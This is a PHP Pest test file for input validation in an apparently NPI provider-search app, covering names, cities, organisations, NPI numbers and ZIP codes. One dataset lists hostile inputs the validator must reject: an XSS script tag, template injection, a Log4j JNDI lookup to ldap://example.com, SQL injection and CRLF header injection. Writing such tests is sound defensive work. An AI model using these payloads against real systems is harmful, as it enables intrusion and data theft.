<?php

use App\Npi\Data\SearchCriteria;
use Illuminate\Support\Facades\Validator;

/**
 * Validation errors for raw input, the same way the pages will check it:
 * through fromArray() first, then SearchCriteria::rules().
 *
 * @param  array<string, mixed>  $input
 * @return array<string, list<string>>
 */
function errorsFor(array $input): array
{
    return Validator::make(SearchCriteria::fromArray($input)->toArray(), SearchCriteria::rules())
        ->errors()
        ->toArray();
}

it('rejects hostile values in name and city fields', function (string $field, string $value) {
    expect(errorsFor([$field => $value]))->toHaveKey($field);
})->with([
    'first_name',
    'last_name',
    'organization_name',
    'city',
])->with([
    'script tag' => '<script>alert(1)</script>',
    'angle bracket' => 'smith<',
    'template injection' => '{{7*7}}',
    'log4j lookup' => '${jndi:ldap://example.com/a}',
    'SQL comment' => "' OR 1=1 --",
    'extra parameter' => 'smith&limit=200',
    'line break (header injection)' => "smith\r\nSet-Cookie: a=1",
    'null byte' => "smi\0th",
    'backslash' => 'smith\\jones',
    'pipe' => 'smith|jones',
    'percent' => 'smith%20jones',
    'wildcard in the middle' => 'sm*ith',
    'wildcard after one character' => 's*',
    'over 100 characters' => str_repeat('a', 101),
]);

it('accepts an NPI of exactly 10 digits', function () {
    expect(errorsFor(['number' => '1104241314']))->toBe([]);
});

it('rejects an NPI that is not exactly 10 digits', function (string $number) {
    expect(errorsFor(['number' => $number]))->toHaveKey('number');
})->with([
    '9 digits' => '110424131',
    '11 digits' => '11042413145',
    'letter' => '11042413a4',
    'space inside' => '11042 41314',
    'wildcard' => '110424*',
]);

it('accepts a 5 or 9 digit ZIP, or 2 or more digits followed by *', function (string $zip) {
    expect(errorsFor(['postal_code' => $zip]))->toBe([]);
})->with([
    '5 digits' => '32304',
    '9 digits' => '323041669',
    'ZIP+4 with a dash' => '32304-1669',
    '2 digits and wildcard' => '32*',
    '3 digits and wildcard' => '323*',
]);

it('rejects any other ZIP', function (string $zip) {
    expect(errorsFor(['postal_code' => $zip]))->toHaveKey('postal_code');
})->with([
    '4 digits' => '3230',
    '6 digits' => '323041',
    '7 digits' => '3230416',
    'letter' => '32a04',
    'wildcard after 1 digit' => '3*',
    'wildcard alone' => '*',
    'wildcard in the middle' => '32*04',
    'dash in the wrong place' => '323-04',
]);

it('accepts real names and places', function (string $field, string $value) {
    expect(errorsFor([$field => $value]))->toBe([]);
})->with([
    'apostrophe' => ['last_name', "O'Brien"],
    'hyphen' => ['last_name', 'Smith-Jones'],
    'spaces' => ['last_name', 'De La Cruz'],
    'suffix with period' => ['last_name', 'Smith Jr.'],
    'wildcard' => ['last_name', 'smi*'],
    'first name wildcard' => ['first_name', 'rob*'],
    'city with hyphen' => ['city', 'Winston-Salem'],
    'city with apostrophe' => ['city', "Coeur d'Alene"],
    'military city' => ['city', 'APO'],
    'organization with slash' => ['organization_name', 'CVS/pharmacy'],
    'organization with ampersand and comma' => ['organization_name', 'Smith & Sons, LLC'],
    'organization with at sign' => ['organization_name', 'Care @ Home'],
    'organization with number sign' => ['organization_name', '#1 Pharmacy'],
    'organization with quotes and parentheses' => ['organization_name', '"Best" Care (Tallahassee)'],
    'organization wildcard' => ['organization_name', 'walgreen*'],
    'exactly 100 characters' => ['last_name', str_repeat('a', 100)],
]);
